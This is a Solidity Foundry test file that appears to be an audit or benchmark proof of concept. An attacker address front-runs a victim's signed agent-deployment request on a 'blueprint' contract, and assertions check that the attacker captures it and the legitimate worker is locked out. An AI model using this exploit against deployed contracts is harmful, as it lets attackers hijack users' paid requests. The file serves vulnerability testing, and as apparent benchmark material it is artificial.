// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_108_L04_r1 is ExhibitHarness {
    uint256 private constant COST = 100;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), COST);

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        mockToken.mint(victim, COST * 10);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);

        bytes32 pidControl = keccak256("control-project");
        bytes32 pidVictim = keccak256("victim-project");
        bytes32 reqControl = _createSignedRequest(pk, pidControl, "controlProposal");
        bytes32 reqVictim = _createSignedRequest(pk, pidVictim, "victimProposal");

        address legitWorker = address(0x1234);
        vm.prank(legitWorker);
        bool okBefore = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidControl, reqControl)
        );
        assertTrue(okBefore, "legit worker could not claim control request");

        address attacker = address(0xBAD);
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(pidVictim, reqVictim);

        (, address assigned) = blueprint.requestDeploymentStatus(reqVictim);
        assertEq(assigned, attacker, "attacker did not capture victim request");

        vm.prank(legitWorker);
        bool okAfter = _probe(
            "submitDeploymentRequest",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", pidVictim, reqVictim)
        );
        assertFalse(okAfter, "legit worker can still claim victim request");
    }

    function _createSignedRequest(uint256 pk, bytes32 pid, string memory proposal)
        private
        returns (bytes32 req)
    {
        string memory server = "app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, server);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        address relayer = address(0xB0B);
        vm.prank(relayer);
        req = blueprint.createAgentWithTokenWithSig(
            pid, proposal, address(0), server, address(mockToken), sig
        );
    }
}
